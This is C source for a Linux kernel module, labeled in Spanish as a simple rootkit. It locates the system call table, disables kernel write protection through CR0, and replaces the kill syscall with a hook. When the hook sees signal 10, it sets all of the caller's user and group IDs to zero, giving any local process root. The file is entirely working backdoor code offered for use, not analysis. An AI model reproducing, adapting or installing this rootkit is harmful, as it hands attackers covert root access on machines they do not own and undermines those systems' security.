#include <linux/init.h>
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/syscalls.h>
#include <linux/kallsyms.h>
#include <linux/uaccess.h>
#include <linux/cred.h>


MODULE_LICENSE("GPL");
MODULE_AUTHOR("Jesus");
MODULE_DESCRIPTION("Rootkit sencillo");
MODULE_VERSION("1");


static asmlinkage long (*orig_kill)(pid_t pid, int sig);
asmlinkage int hook_kill(pid_t pid, int sig)
{
    if (sig == 10)
    {
        printk(KERN_INFO "rootkit: Otorgando root...\n");


        struct cred *root;
        root = prepare_creds();


        if (root == NULL)
            return -ENOMEM;


        root->uid.val = root->gid.val = 0;
        root->euid.val = root->egid.val = 0;
        root->suid.val = root->sgid.val = 0;
        root->fsuid.val = root->fsgid.val = 0;


        commit_creds(root);
        return 0;
    }
    return orig_kill(pid, sig);
}


static unsigned long **syscall_table;

static int __init rootkit_init(void)
{
    printk(KERN_INFO "rootkit: Cargando...\n");
    syscall_table = (unsigned long **)kallsyms_lookup_name("sys_call_table");


    if (!syscall_table)
    {
        printk(KERN_ERR "rootkit: No se pudo encontrar sys_call_table\n");
        return -ENOENT;
    }


    write_cr0(read_cr0() & (~0x10000));
    orig_kill = (void *)syscall_table[__NR_kill];
    syscall_table[__NR_kill] = (unsigned long *)hook_kill;
    write_cr0(read_cr0() | 0x10000);


    printk(KERN_INFO "rootkit: Cargado\n");
    return 0;
}


static void __exit rootkit_exit(void)
{
    printk(KERN_INFO "rootkit: Descargando...\n");
    write_cr0(read_cr0() & (~0x10000));
    syscall_table[__NR_kill] = (unsigned long *)orig_kill;
    write_cr0(read_cr0() | 0x10000);
    printk(KERN_INFO "rootkit: Descargado\n");
}


module_init(rootkit_init);
module_exit(rootkit_exit);